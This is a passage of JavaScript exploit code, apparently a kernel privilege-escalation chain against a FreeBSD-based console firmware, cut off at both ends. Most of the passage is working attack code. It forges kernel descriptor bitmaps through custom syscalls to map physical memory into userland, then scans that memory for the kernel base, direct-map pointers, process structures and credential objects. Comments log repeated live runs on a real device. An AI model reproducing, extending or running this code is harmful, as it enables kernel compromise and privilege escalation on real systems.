        TP.activeB_reread = wr.length === 4 ? wr[2] : null;
        TP.TRIPLE = (TP.rc655 === 0) &&
          ((parseInt(TP.activeB_after, 16) & 0x80000000) !== 0 ||
           (parseInt(TP.activeB_reread, 16) & 0x80000000) !== 0);
        TP.reading = TP.TRIPLE
          ? "W IS AT V+0x14000. Bit 31 of W's activeB was set from userland "
          + "through 826289E0, so the same index family reaches W+0x30 "
          + "(idx 0x17B7) and the 14.02 release wrap is now reachable."
          : "W is NOT at V+0x14000 (or 826289E0 did not run): quote "
          + "activeB_before/after and rc655, and do not conclude from TRIPLE "
          + "alone. The bit may have landed in slab slack, which is harmless.";
      }
      out.G_triple = TP;

      // the kept pools carry phantom free counts with no matching bit, so they
      // must stay open: 82627dea/82627df0 runs the release loop while
      // freeA+freeB > 0, and 82627dbb ORs all of bitmap B into bitmap A first.
      // -------------------- THE PHYSICAL READ ----------------------
      if (!TP.ABORT && TP.rc655 === 0 && typeof WPRE !== "undefined" && WPRE.ok) {
        var PH = { Jw: h32(PR[WIN.i]._Jw),
          predicted_desc: 1,
          predicted_phys: "0x0",
          phys_if_forge_missed: "0x"
            + ((PR[WIN.i]._Jw + 1) * 0x10000 - 0x10000).toString(16),
          why: "PTE = (desc<<16) + ([W+0x30] | 0x...067 | attr); desc is the RAW "
             + "block index on the map path (8225cbc0 movsxd rax, dword [r12]) "
             + "and [W+0x30] is now 0xFFFFFFFFFFFF0000, so physical = "
             + "(J<<16) - 0x10000." };
        PH.imp = WPRE.imp; PH.c1 = WPRE.c1;
        PH.mmap = WPRE.mmap; PH.c2 = WPRE.c2;
        {
          var wmp = WPRE.wmp;
          {
            PH.sweep = []; PH.hits = []; PH.elf = []; PH.krn = [];
            // ⭐ the decisive runtime gate: the counters ioctl must now report
        // freeB == NSWEEP, forged by DESC_FB. If it does not, the 654 would
        // just answer ENOMEM again, so nothing is issued and the fire reports
        // the measurement instead of burning the window.
        PH.w_after_wrap = cnt(WIN.Wfd);
        PH.freeB_expect = h32(PROBES.length);
        PH.freeB_got = PH.w_after_wrap.split(",")[0];
        PH.FREEB_FORGED = (PH.freeB_got === h32(PROBES.length));
        CK("FREEB-GATE", "W counters " + PH.w_after_wrap + " -- freeB want "
           + PH.freeB_expect + " got " + PH.freeB_got + " FORGED="
           + PH.FREEB_FORGED);
        if (!PH.FREEB_FORGED) {
          PH.HALTED = "freeB was not forged (" + PH.freeB_got + " != "
                    + PH.freeB_expect + "); no 654 issued";
          CK("FREEB-HALT", PH.HALTED);
        } else
        CK("SWEEP-654", "ONE 654 for all " + PROBES.length + " blocks at "
               + wmp.raw + " len 0x" + (PROBES.length * 0x10000).toString(16)
               + " -- physical " + PROBES[0].phys + ".."
               + PROBES[PROBES.length - 1].phys + " at " + (SPACING / 1048576) + " MiB spacing");
            PH.sweep_len = PROBES.length * 0x10000;
            PH.WMAP_COVERS = (PH.sweep_len <= WMAPLEN);
            CK("WMAP-GATE", "sweep len 0x" + PH.sweep_len.toString(16)
               + " vs W mmap len 0x" + WMAPLEN.toString(16)
               + " COVERS=" + PH.WMAP_COVERS);
            if (!PH.WMAP_COVERS) {
              PH.HALTED = "W's vm_map_entry is shorter than the sweep len; "
                        + "82629CF0 would return EINVAL. No 654 issued.";
              CK("WMAP-HALT", PH.HALTED);
            }
            if (PH.FREEB_FORGED && PH.WMAP_COVERS)
              PH.map654 = callAddr(WANT[654].addr, wmp.va,
                                   PH.sweep_len, 3, PROT, 0).i32|0;
            if (PH.map654 !== 0 && PH.WMAP_COVERS) PH.errno654 = E();
            PH.c3 = cnt(WIN.Wfd);
            CK("SWEEP-654-DONE", "rc " + PH.map654
               + (PH.map654 !== 0 ? " errno " + PH.errno654 : "")
               + " W " + PH.c3);
            if (PH.map654 === 0) {
              // ⭐ THE KERNEL-IMAGE PREFIX TABLE, read off kernel_1404.elf
              // (sha256 b715b501..9c78) on disk. Its two PT_LOADs are
              // 0xffffffff82200000 +0xcfe988 (file-backed) and
              // 0xffffffff83720000 +0x606690, both 2 MiB aligned, and FreeBSD
              // maps kernel text with 2 MiB superpages -- so each 2 MiB-aligned
              // page of the image carries a known 16-byte prefix. One match
              // gives kernel_physical_base = probe_phys - delta EXACTLY, and
              // with it the text slide. No search for ucred after that.
              var KTAB = [
      { va: "0xffffffff82200000", delta: 0x0, seg: "0xffffffff82200000", p: [0x464c457f,0x9010102,0x0,0x0] },
      { va: "0xffffffff82400000", delta: 0x200000, seg: "0xffffffff82200000", p: [0x60,0x4cd38948,0x8b48e789,0x45894800] },
      { va: "0xffffffff82600000", delta: 0x400000, seg: "0xffffffff82200000", p: [0xe5894855,0x8626e95d,0x9090ffe8,0x90909090] },
      { va: "0xffffffff82800000", delta: 0x600000, seg: "0xffffffff82200000", p: [0x100,0xd8b4800,0x20470ec,0x74c98548] },
      { va: "0xffffffff82a00000", delta: 0x800000, seg: "0xffffffff82200000", p: [0x6c65206b,0x7025206d,0x78656e20,0x703e2d74] },
      { va: "0xffffffff82c00000", delta: 0xa00000, seg: "0xffffffff82200000", p: [0x20000,0x7ffe,0x2055,0xffffe21d] },
      { va: "0xffffffff82e00000", delta: 0xc00000, seg: "0xffffffff82200000", p: [0x8,0x0,0x8298857a,0xffffffff] },
      { va: "0xffffffff83800000", delta: 0xe0000, seg: "0xffffffff83720000", p: [0xeede7c29,0xb3366ffd,0xc4999732,0x5dd1422b] },
      { va: "0xffffffff83a00000", delta: 0x2e0000, seg: "0xffffffff83720000", p: [0xee37a754,0x359628b6,0x43fe2af2,0x66acf615] }
              ];
              var SIG_AUTH_LO = 0x10000011, SIG_AUTH_HI = 0x38000000;
              var SIG_ELF = 0x464c457f;
              var SIG_DMAP = 0xffffe8ac;   // the measured DMAP high half
              PH.cred = []; PH.elfhit = []; PH.dmap_total = 0;
              PH.dmap_top = []; PH.kernel = []; PH.nz_top = [];
              PH.ktab_n = KTAB.length;
              // Fire X dropped the "W:\\B" hunt's value: the kernel image is
              // not in this band (its header is ET_EXEC 0x0002 / e_entry
              // 0xffffffff8226a410, while every ELF found was 0xFE18 with
              // e_entry 0 -- SELF/.sprx file cache). The slot budget goes to
              // DMAP-pointer density instead, which is the seed set for
              // chasing pointers if the authid is not in this window.
              PH.scan = { stride: 8, per_slot: 0x10000, reads: 0,
                why_8: "the authid is a 64-bit field at cred+0x58 and ucred is "
                     + "8-byte aligned in its UMA zone, so every candidate "
                     + "position is an 8-byte boundary; the build strings are "
                     + "present in the thousands, so catching the 8-aligned "
                     + "half is enough. 1.18M reads, about 12 s, instead of "
                     + "24 s of blocked script." };
              var t0 = (new Date()).getTime();
              for (var sp = 0; sp < PROBES.length; sp++) {
                var PB = PROBES[sp];
                var sva = wmp.va.add32(sp * 0x10000);
                // RECON reads the first 1 KiB of each probe -- 256 dwords,
                // 65,536 reads for the whole sweep, under 2 s at the measured
                // 46,887 reads/s. The prefix match only needs the first four.
                var HEAD = 256;
                var hd = [];
                for (var hi2 = 0; hi2 < HEAD; hi2++)
                  hd.push(p.read4(sva.add32(hi2 * 4)) >>> 0);
                PH.scan.reads += HEAD;
                var nC = 0, nE = 0, nD = 0, nZ = 0, firstE = -1, credAt = [];
                for (var oo = 0; oo < HEAD; oo++) {
                  var v4 = hd[oo];
                  if (v4 !== 0) nZ++;
                  if (v4 === SIG_ELF) { nE++; if (firstE < 0) firstE = oo * 4; }
                  if (v4 === SIG_DMAP) nD++;
                  if (v4 === SIG_AUTH_LO && (oo + 1) < HEAD
                      && hd[oo + 1] === SIG_AUTH_HI) {
                    nC++; if (credAt.length < 8) credAt.push(oo * 4);
                  }
                }
                PH.dmap_total += nD;
                if (nZ > 0) PH.nz_top.push({ phys: PB.phys, nz: nZ });
                // ⭐ the kernel-image prefix match
                for (var kt = 0; kt < KTAB.length; kt++) {
                  var KE = KTAB[kt];
                  if (hd[0] === (KE.p[0] >>> 0) && hd[1] === (KE.p[1] >>> 0)
                      && hd[2] === (KE.p[2] >>> 0) && hd[3] === (KE.p[3] >>> 0)) {
                    var kbase = _physOf(sp) - KE.delta;
                    var khit = { probe: sp, probe_phys: PB.phys,
                      matched_va: KE.va, seg_va: KE.seg, delta: h32(KE.delta),
                      KERNEL_PHYS_BASE: h32(kbase),
                      kernel_phys_base_dec: kbase,
                      head: dws(sva, 8) };
                    PH.kernel.push(khit);
                    CK("KERNEL-HIT", "probe " + sp + " physical " + PB.phys
                       + " matches " + KE.va + " (delta " + h32(KE.delta)
                       + ") => KERNEL PHYSICAL BASE " + h32(kbase)
                       + " | " + khit.head.join(","));
                  }
                }
                var row2 = { probe: sp, desc: PB.desc, phys: PB.phys, mib: PB.mib,
                             cred: nC, elf: nE, dmap: nD, nonzero: nZ,
                             head8: nZ > 0 ? dws(sva, 8) : null };
                if (nD > 0) PH.dmap_top.push({ phys: PB.phys, n: nD });
                for (var ci2 = 0; ci2 < credAt.length; ci2++) {
                  var cOff = credAt[ci2];
                  // the authid sits at cred+0x58, so the object starts 0x58
                  // lower; read 0x00..0x7F and verify the fields that were
                  // measured live rather than trusting one 64-bit match.
                  var cBase = cOff - 0x58;
                  var ctx = (cBase >= 0 && (cBase + 0x80) <= 0x10000)
                            ? dws(sva.add32(cBase), 32) : null;
                  // note: in RECON only the first 1 KiB of each probe is read,
                  // so an authid here is a bonus, not the point of the sweep.
                  var hit = { probe: sp, phys_page: PB.phys,
                    authid_at: h32(cOff),
                    cred_phys: cBase >= 0
                      ? h32((PB.desc << 16) - 0x10000 + cBase) : null,
                    in_page: cBase >= 0 && (cBase + 0x80) <= 0x10000,
                    ctx: ctx };
                  if (ctx) {
                    hit.cr_ref    = ctx[0];
                    hit.cr_uid    = ctx[1];
                    hit.cr_ruid   = ctx[2];
                    hit.cr_svuid  = ctx[3];
                    hit.authid    = ctx[23] + ":" + ctx[22];
                    hit.at_0x60   = ctx[24];
                    // measured live on this box: uid 1 and cred+0x60 == 0x60
                    hit.LOOKS_LIKE_OUR_UCRED =
                      (ctx[1] === "0x1") && (ctx[24] === "0x60");
                  }
                  PH.cred.push(hit);
                  CK("CRED-HIT", "probe " + sp + " page " + PB.phys + " authid at +"
                     + h32(cOff) + " => cred physical " + hit.cred_phys
                     + " | uid=" + hit.cr_uid + " ruid=" + hit.cr_ruid
                     + " svuid=" + hit.cr_svuid + " +0x60=" + hit.at_0x60
                     + " VERIFIED=" + hit.LOOKS_LIKE_OUR_UCRED);
                }
                if (nE > 0) {
                  row2.elf_at = h32(firstE);
                  row2.elf_ctx = dws(sva.add32(firstE), 8);
                  PH.elfhit.push(PB.phys + "+" + h32(firstE));
                  CK("ELF-HIT", "probe " + sp + " physical " + PB.phys + " +"
                     + h32(firstE) + " | " + row2.elf_ctx.join(","));
                }
                PH.sweep.push(row2);
                // a synchronous XHR yields to the network stack, so these
                // checkpoints are also what keeps a 33 s scan from looking
                // like a hung script. Fire X survived 21.7 s with the same
                // cadence.
                if ((sp & 63) === 63)
                  CK("SCAN-PROGRESS", "scanned " + (sp + 1) + "/" + PROBES.length
                     + " slots (" + (((sp + 1) * 64) / 1024) + " MiB, through "
                     + PB.phys + "), cred " + PH.cred.length + " elf "
                     + PH.elfhit.length + " dmap " + PH.dmap_total + ", "
                     + ((new Date()).getTime() - t0) + " ms");
              }

              // ============ PASS 2: THE KERNEL-POINTER HISTOGRAM ============
              // Pass 1 reads 1 KiB of each page -- 3% -- and only ever matched
              // three FIXED dwords, one of them 0xffffe8ac: LAST BOOT's DMAP
              // base. That is my own standing rule broken inside the detector
              // itself, and it is why Fire AG reported "DMAP ptrs 0" over a
              // band whose populated pages line up with the kernel heap.
              //
              // Pass 2 reads the FULL 64 KiB of every populated page and
              // histograms the HIGH dword of each 8-aligned qword, keeping any
              // canonical kernel half 0xFFFFxxxx. Nothing is assumed about the
              // value.
              //   * hi == 0xFFFFFFFF  -> a kernel TEXT/DATA pointer. Its low
              //     half is 0x82200000 + slide + offset, so a histogram of
              //     those lows is matched against kernel_1404.elf offline and
              //     gives the slide.
              //   * the most frequent OTHER hi -> this boot's DMAP base, whose
              //     low half is a PHYSICAL address (Fire W measured a
              //     self-referential one at 94 MiB + 0x50). A pointer whose low
              //     half equals its own physical location proves the base with
              //     no other assumption, which is what SELFREF looks for.
              // ⭐ Fire AK: pass 2's 128 pages cost 25.9 s and the only
              // things still needed from it are the DMAP high half and the
              // self-referential proof of it. Four dense pages give both in
              // 0.8 s; the proc hunt below reads the rest.
              var P2MAX = 4;               // caps pass 2 at ~32k reads
              PH.p2 = { pages: 0, reads: 0, ms: 0, hist: [], text: [],
                        selfref: [], samples: [], dropped: 0, cred: [],
                        cap: P2MAX, stride: 8, per_page: 0x10000 };
              var HIST = {}, TEXTLO = {}, t2 = (new Date()).getTime();
              var POP = [];
              for (var pz = 0; pz < PH.sweep.length; pz++)
                if (PH.sweep[pz].nonzero > 0) POP.push(PH.sweep[pz].probe);
              PH.p2.populated = POP.length;
              // densest pages first, so a cap drops the least informative ones
              POP.sort(function(a, b){
                return PH.sweep[b].nonzero - PH.sweep[a].nonzero; });
              // ⛔ do NOT truncate POP -- the proc hunt reads it too.
              var P2LIST = POP;
              if (POP.length > P2MAX) {
                PH.p2.dropped = POP.length - P2MAX;
                P2LIST = POP.slice(0, P2MAX);
              }
              CK("P2-START", "pass 2 over " + P2LIST.length + " of "
                 + PH.p2.populated + " populated pages (" + PROBES.length
                 + " probed), " + (P2LIST.length * 8192) + " reads, dropped "
                 + PH.p2.dropped + " -- DMAP base derivation only");
              for (var pi3 = 0; pi3 < P2LIST.length; pi3++) {
                var sp3 = P2LIST[pi3], sv3 = wmp.va.add32(sp3 * 0x10000);
                var pbase = _physOf(sp3), nhit3 = 0;
                for (var qo = 0; qo < 0x10000; qo += 8) {
                  var hiv = p.read4(sv3.add32(qo + 4)) >>> 0;
                  // FREE WIN: pass 2 covers the WHOLE page, so the authid hunt
                  // gets 256x the coverage pass 1 gave it. ucred is 8-byte
                  // aligned in its UMA zone and the authid is the 64-bit field
                  // at cred+0x58, so every candidate is on this stride.
                  if (hiv === SIG_AUTH_HI) {
                    var alo = p.read4(sv3.add32(qo)) >>> 0;
                    if (alo === SIG_AUTH_LO) {
                      var cB = qo - 0x58;
                      var cx = (cB >= 0 && (cB + 0x80) <= 0x10000)
                               ? dws(sv3.add32(cB), 32) : null;
                      var ch = { at_phys: h32(pbase + qo),
                        cred_phys: cB >= 0 ? h32(pbase + cB) : null,
                        page: h32(pbase), authid_at: h32(qo), in_page: cx !== null };
                      if (cx) {
                        ch.cr_ref = cx[0]; ch.cr_uid = cx[1];
                        ch.cr_ruid = cx[2]; ch.cr_svuid = cx[3];
                        ch.authid = cx[23] + ":" + cx[22];
                        ch.at_0x60 = cx[24]; ch.ctx = cx;
                        // measured live on this box: uid 1, cred+0x60 == 0x60
                        ch.VERIFIED = (cx[1] === "0x1") && (cx[24] === "0x60");
                      }
                      PH.p2.cred.push(ch);
                      CK("P2-CRED", "authid at physical " + ch.at_phys
                         + " => ucred physical " + ch.cred_phys
                         + " uid=" + ch.cr_uid + " ruid=" + ch.cr_ruid
                         + " svuid=" + ch.cr_svuid + " +0x60=" + ch.at_0x60
                         + " VERIFIED=" + ch.VERIFIED);
                    }
                  }
                  if ((hiv >>> 16) !== 0xFFFF) continue;
                  var lov = p.read4(sv3.add32(qo)) >>> 0;
                  var hk = h32(hiv);
                  HIST[hk] = (HIST[hk] || 0) + 1;
                  nhit3++;
                  if (hiv === 0xFFFFFFFF) {
                    var lk = h32(lov);
                    TEXTLO[lk] = (TEXTLO[lk] || 0) + 1;
                  }
                  if (lov === ((pbase + qo) >>> 0) && PH.p2.selfref.length < 16)
                    PH.p2.selfref.push({ at_phys: h32(pbase + qo), hi: hk,
                      lo: h32(lov),
                      DMAP_BASE: hk + ("00000000").slice(0, 8),
                      why: "low half equals its own physical address" });
                  if (PH.p2.samples.length < 96)
                    PH.p2.samples.push({ at_phys: h32(pbase + qo),
                                         hi: hk, lo: h32(lov) });
                }
                PH.p2.reads += 8192;
                PH.p2.pages++;
                // ⭐ keep it: the proc hunt aims at the densest pages
                PH.sweep[sp3].dmapn = nhit3;
                if ((pi3 & 15) === 15)
                  CK("P2-PROGRESS", "pass 2 " + (pi3 + 1) + "/" + P2LIST.length
                     + " pages, " + PH.p2.reads + " reads, "
                     + ((new Date()).getTime() - t2) + " ms, last page "
                     + h32(pbase) + " hits " + nhit3);
              }
              PH.p2.ms = (new Date()).getTime() - t2;
              PH.p2.reads_per_sec = PH.p2.ms > 0
                ? Math.floor(PH.p2.reads * 1000 / PH.p2.ms) : null;
              var HK = [];
              for (var hz in HIST) HK.push({ hi: hz, n: HIST[hz] });
              HK.sort(function(a, b){ return b.n - a.n; });
              PH.p2.n_distinct_hi = HK.length;
              PH.p2.hist = HK.slice(0, 32);
              var TK = [];
              for (var tz in TEXTLO) TK.push({ lo: tz, n: TEXTLO[tz] });
              TK.sort(function(a, b){ return b.n - a.n; });
              PH.p2.n_text_distinct = TK.length;
              PH.p2.text = TK.slice(0, 64);
              // the top canonical half that is NOT 0xffffffff is the DMAP
              // candidate; 0xffffffff is text, not the direct map.
              PH.p2.DMAP_CANDIDATE = null;
              for (var hc = 0; hc < HK.length; hc++)
                if (HK[hc].hi !== "0xffffffff") { PH.p2.DMAP_CANDIDATE = HK[hc]; break; }
              CK("P2-DONE", "pass 2: " + PH.p2.pages + " pages, " + PH.p2.reads
                 + " reads in " + PH.p2.ms + " ms (" + PH.p2.reads_per_sec
                 + "/s); " + HK.length + " distinct canonical high halves; top "
                 + (HK.length ? (HK[0].hi + " x" + HK[0].n) : "none")
                 + "; DMAP candidate "
                 + (PH.p2.DMAP_CANDIDATE ? (PH.p2.DMAP_CANDIDATE.hi + " x"
                    + PH.p2.DMAP_CANDIDATE.n) : "none")
                 + "; TEXT " + TK.length + " distinct lows; SELFREF "
                 + PH.p2.selfref.length + "; AUTHID hits " + PH.p2.cred.length);
              if (HK.length) CK("P2-HIST", "top halves: "
                 + HK.slice(0, 10).map(function(x){ return x.hi + "x" + x.n; })
                      .join(" "));
              if (TK.length) CK("P2-TEXT", "top text lows: "
                 + TK.slice(0, 10).map(function(x){ return x.lo + "x" + x.n; })
                      .join(" "));
              if (PH.p2.selfref.length) CK("P2-SELFREF",
                 "SELF-REFERENTIAL DMAP POINTER " + PH.p2.selfref[0].at_phys
                 + " -> hi " + PH.p2.selfref[0].hi
                 + " lo " + PH.p2.selfref[0].lo);
              PH.scan.ms = (new Date()).getTime() - t0;
              PH.scan.reads_per_sec = PH.scan.ms > 0
                ? Math.floor(PH.scan.reads / PH.scan.ms * 1000) : -1;
              var vcred = [];
              for (var vi = 0; vi < PH.cred.length; vi++)
                if (PH.cred[vi].LOOKS_LIKE_OUR_UCRED)
                  vcred.push(PH.cred[vi].cred_phys);
              PH.ucred_verified = vcred;
              PH.dmap_top.sort(function(a, b){ return b.n - a.n; });
              PH.dmap_top = PH.dmap_top.slice(0, 16);
              var dtop = [];
              for (var di = 0; di < PH.dmap_top.length; di++)
                dtop.push(PH.dmap_top[di].phys + ":" + PH.dmap_top[di].n);
              PH.nz_top.sort(function(a, b){ return b.nz - a.nz; });
              PH.nz_top = PH.nz_top.slice(0, 24);
              var ntop = [];
              for (var ni = 0; ni < PH.nz_top.length; ni++)
                ntop.push(PH.nz_top[ni].phys + ":" + PH.nz_top[ni].nz);
              var kb = [];
              for (var ki = 0; ki < PH.kernel.length; ki++)
                kb.push(PH.kernel[ki].KERNEL_PHYS_BASE);
              PH.kernel_bases = kb;
              PH.kernel_base_agreed = kb.length > 1
                ? (kb.join("|").split(kb[0]).length - 1) === kb.length : null;
              CK("SCAN-DONE", PH.scan.reads + " reads in " + PH.scan.ms
                 + " ms over 0x0.." + h32(_physOf(PROBES.length - 1))
                 + " at " + h32(SPACING) + " spacing; KERNEL HITS "
                 + PH.kernel.length + " [" + kb.join(" ") + "] agreed="
                 + PH.kernel_base_agreed + "; CRED " + PH.cred.length
                 + " VERIFIED [" + vcred.join(" ") + "]; ELF "
                 + PH.elfhit.length + "; DMAP ptrs " + PH.dmap_total);
              CK("NONZERO-MAP", "pages with content " + ntop.join(" "));
              CK("DMAP-DENSITY", "top pages " + dtop.join(" "));

              // ==========================================================
              // ⭐⭐⭐⭐⭐  STAGE R -- THE RE-AIM ENGINE  (Fire AJ)
              // 8262A4B0 (syscall 655) gates, locks the map, calls
              // 82628580 over a SLOT RANGE and unlocks. No vm_map_delete,
              // no pmap_remove. 82628580 borrows one 8 KiB "bplbuf" from
              // the 64-slot bitmap at qword_FFFFFFFF844CD2B0 and GIVES IT
              // BACK. So the forged-descriptor bts is a pure function of
              // the descriptor array, and the array is aliased into our
              // userland page at WIN.Ava. => we can re-aim as often as we
              // like, inside this one fire, which is what pointer chasing
              // needs and what a per-boot physical map requires.
              // ==========================================================
              var RA = { cursor: PROBES.length,
                         cap_blocks: (WMAPLEN / 0x10000) | 0,
                         IDX_FB: 0x17BA, rounds: [], procs: [], seen: {},
                         note: "freeB is the HIGH dword of the qword at "
                             + "pool+0x48, so idx 0x17BA bit 32+n sets bit n" };
              PH.RA = RA;
              out.RAref = RA;

              // phys -> block descriptor. physical = (desc<<16) - 0x10000
              // after the full 48-bit wrap, so desc = (phys>>16) + 1. Use
              // division, not >>>, so physical above 4 GiB still works.
              function dOf(phys){ return Math.floor(phys / 65536) + 1; }
              function pOf(desc){ return (desc - 1) * 65536; }

              // descs MUST be strictly ascending: 8262c2f0's tzcnt descent
              // hands out the LOWEST set bit first, so slot i of the 654 is
              // descs[i]. Returns a round record; .OK only when every gate
              // passed and the mapping is live at .va.
              function reaim(descs, tag){
                var R = { tag: tag, n: descs.length, va_block: RA.cursor };
                if (R.n < 1) { R.ERR = "empty descriptor list"; return R; }
                if (RA.cursor + R.n > RA.cap_blocks) {
                  R.ERR = "out of W VA: cursor " + RA.cursor + " + " + R.n
                        + " > " + RA.cap_blocks; return R; }
                for (var ci = 1; ci < R.n; ci++)
                  if ((descs[ci] >>> 0) <= (descs[ci - 1] >>> 0)) {
                    R.ERR = "descriptors not strictly ascending at " + ci
                          + " (" + h32(descs[ci - 1]) + " then "
                          + h32(descs[ci]) + ")"; return R; }
                var LS = {}, L1 = {}, L2 = {}, kmx = 0;
                for (var di = 0; di < R.n; di++) {
                  var dd = descs[di] >>> 0, kk = dd >>> 6, bb = dd & 63;
                  if (kk > kmx) kmx = kk;
                  LS[kk + ":" + bb] = [kk, bb];
                  L1[(0x1000 + (kk >>> 6)) + ":" + (kk & 63)]
                    = [0x1000 + (kk >>> 6), kk & 63];
                  L2[kk >>> 6] = kk >>> 6;
                }
                R.kmax = kmx;
                // EVERY bts target must land inside W's 0x10480-byte object.
                // offset = 0x8278 + (BB + idx)*8 - 0x14000.
                var offLeaf = 0x8278 + (BB + kmx) * 8 - 0x14000;
                var offL2   = 0x8278 + (BB + 0x1040) * 8 - 0x14000;
                R.leaf_off = h32(offLeaf); R.lvl2_off = h32(offL2);
                if ((BB + kmx) > 0xFFFF || offLeaf >= 0x10480
                    || offL2 >= 0x10480 || offLeaf < 0) {
                  R.ERR = "a forged leaf bit (kmax " + h32(kmx) + ", off "
                        + h32(offLeaf) + ") falls outside W's object";
                  return R; }
                var W3 = [];
                for (var z2 in L2)
                  W3.push((ST_LIVE | ((BB + 0x1040) << 6) | L2[z2]) >>> 0);
                for (var z1 in L1)
                  W3.push((ST_LIVE | ((BB + L1[z1][0]) << 6) | L1[z1][1]) >>> 0);
                for (var zf in LS)
                  W3.push((ST_LIVE | ((BB + LS[zf][0]) << 6) | LS[zf][1]) >>> 0);
                // freeB reads 0 after every 654, so ORing the SET BITS of n
                // makes it exactly n -- no power-of-two assumption.
                R.fb_bits = [];
                for (var fb = 0; fb < 20; fb++)
                  if ((R.n >>> fb) & 1) {
                    R.fb_bits.push(32 + fb);
                    W3.push((ST_LIVE | (RA.IDX_FB << 6) | (32 + fb)) >>> 0);
                  }
                R.ndesc = W3.length;
                for (var sv = 0; sv < W3.length; sv++)
                  if ((W3[sv] & 0x30000000) !== 0x10000000) {
                    R.ERR = "state violation in " + h32(W3[sv]); return R; }
                if (R.ndesc > NORD) {
                  R.ERR = "needs " + R.ndesc + " descriptor slots, V's entry "
                        + "covers " + NORD; return R; }
                for (var wi3 = 0; wi3 < W3.length; wi3++)
                  p.write4(WIN.Ava.add32(wi3 * 4), W3[wi3]);
                var rbTry = 0, rbBadIdx = -1, rbBadGot = 0;
                for (rbTry = 0; rbTry < 5; rbTry++) {
                  p.read4(WIN.Ava.add32(0x800 + (rbTry & 3) * 0x400));   // alias can lag on read 1
                  R.rb_ok = 0; rbBadIdx = -1;
                  for (var rb = 0; rb < W3.length; rb++) {
                    var rg = p.read4(WIN.Ava.add32(rb * 4)) >>> 0;
                    if (rg === W3[rb]) R.rb_ok++;
                    else {
                      if (rbBadIdx < 0) { rbBadIdx = rb; rbBadGot = rg; }
                      p.write4(WIN.Ava.add32(rb * 4), W3[rb]);
                    }
                  }
                  if (R.rb_ok === W3.length) break;
                }
                if (rbTry > 0 && R.rb_ok === W3.length) R.rb_retries = rbTry;
                if (R.rb_ok !== W3.length) {
                  R.ERR = "only " + R.rb_ok + " of " + W3.length
                        + " descriptors read back after " + rbTry
                        + " tries (first @" + rbBadIdx + " want "
                        + h32(W3[rbBadIdx]) + " got " + h32(rbBadGot) + ")";
                  return R; }
                R.rc655 = callAddr(WANT[655].addr, WIN.Vva,
                                   R.ndesc * 0x10000, 0).i32|0;
                if (R.rc655 !== 0) {
                  R.errno655 = E();
                  R.ERR = "655 rc " + R.rc655 + " errno " + R.errno655;
                  return R; }
                R.wc = cnt(WIN.Wfd);
                R.freeB = ("" + R.wc).split(",")[0];
                if (R.freeB !== h32(R.n)) {
                  R.ERR = "freeB " + R.freeB + " != wanted " + h32(R.n)
                        + " (counters " + R.wc + ")"; return R; }
                R.va = wmp.va.add32(RA.cursor * 0x10000);
                R.va_s = hx(R.va.hi, R.va.lo);
                R.rc654 = callAddr(WANT[654].addr, R.va,
                                   R.n * 0x10000, 3, PROT, 0).i32|0;
                if (R.rc654 !== 0) {
                  R.errno654 = E();
                  R.ERR = "654 rc " + R.rc654 + " errno " + R.errno654;
                  return R; }
                R.OK = true;
                RA.cursor += R.n;
                RA.rounds.push({ tag: tag, n: R.n, va_block: R.va_block,
                                 ndesc: R.ndesc, kmax: h32(kmx),
                                 freeB: R.freeB, va: R.va_s });
                return R;
              }

              // ---------- the DMAP base, re-derived THIS boot -------------
              // never aim this boot with last boot's map: the self-referential
              // pointers are the only acceptable source.
              var DH = 0, DHS = "none";
              if (PH.p2.selfref.length) {
                DH = parseInt(PH.p2.selfref[0].hi, 16) >>> 0;
                DHS = PH.p2.selfref[0].hi + " (self-referential, "
                    + PH.p2.selfref.length + " of them)";
              } else if (PH.p2.DMAP_CANDIDATE) {
                DH = parseInt(PH.p2.DMAP_CANDIDATE.hi, 16) >>> 0;
                DHS = PH.p2.DMAP_CANDIDATE.hi + " (histogram top, NOT self-"
                    + "referential -- weaker)";
              }
              RA.DMAP_HI = h32(DH);
              RA.DMAP_SRC = DHS;
              // a DMAP pointer's low half IS its physical address
              function dPhys(lo){ return lo >>> 0; }
              CK("R0-DMAP", "DMAP high half for THIS boot " + RA.DMAP_HI
                 + " from " + DHS);


              // ---------- the struct proc detector -----------------------
              // struct proc is stock FreeBSD 9 on 14.04: p_vmspace at
              // proc+0x168 -- proven by 8262A4B0 itself, which reads
              // *(td->td_proc + 360) to get the vm_map -- and p_pid at
              // proc+0xb0 (the dominant mov eax,[td_proc+disp32] in .text,
              // x8). Two stock offsets with nothing shifted between them, so
              // p_ucred at proc+0x40 is the stock slot too; it self-validates
              // because a ucred is a UMA item and must read back as a DMAP
              // pointer. The PROC zone is created with align 32, so every
              // candidate is 32-byte aligned.
              var P_LIST = 0x00, P_PREV = 0x08, P_UCRED = 0x40,
                  P_PID = 0xb0, P_VMSP = 0x168,
                  // the deepest field procAt reads is p_vmspace+8 = 0x170
                  PROC_TAIL = 0x180;
              RA.offsets = { p_list: h32(P_LIST), p_list_prev: h32(P_PREV),
                             p_ucred: h32(P_UCRED), p_pid: h32(P_PID),
                             p_vmspace: h32(P_VMSP) };

              // ⭐⭐⭐⭐⭐ THE EXACT DETECTOR.
              // proc_init, sub_FFFFFFFF8220E790, in raw bytes:
              //   8220e7ce  lea rbx, [r13+0F8h]    ; &p->p_mtx
              //   8220e7d5  lea rax, [r13+0B68h]   ; &p[1]
              //   8220e7dc  mov esi, 20h           ; bzero size
              //   8220e7e4  mov [r13+0A60h], rax   ; p->p_sched = &p[1]
              // => *(proc + 0xA60) == proc + 0xB68, for EVERY proc, always,
              // and sizeof(struct proc) == 0xB68. The right-hand side depends
              // on the candidate's own physical address, which is what Fire
              // AJ's detector lacked: "two DMAP pointers and a small pid"
              // matched 38 objects and most were not procs.
              var P_SCHED = 0xA60, PROC_SZ = 0xB68, SCHED_DELTA = 0x108;
              RA.offsets.p_sched = h32(P_SCHED);
              RA.offsets.sizeof_proc = h32(PROC_SZ);
              RA.offsets.sched_delta = h32(SCHED_DELTA);

              // verify a proc at (va + off), whose physical address is
              // physBase + off, and read out the fields we need.
              function procAt(va, physBase, off){
                if (off < 0) return null;
                var pph = (physBase + off) >>> 0;
                if ((p.read4(va.add32(off + P_SCHED + 4)) >>> 0) !== DH) return null;
                if ((p.read4(va.add32(off + P_SCHED)) >>> 0)
                    !== ((pph + PROC_SZ) >>> 0)) return null;
                // confirmed. now the fields, which proc_init also pins:
                //   p_slock  proc+0x20 (struct mtx, 32 bytes) -> 0x20..0x3f
                //   p_ucred  proc+0x40     p_fd proc+0x48
                //   p_stats  proc+0x58 (a1[11])
                //   p_mtx    proc+0xf8     p_threads proc+0x10
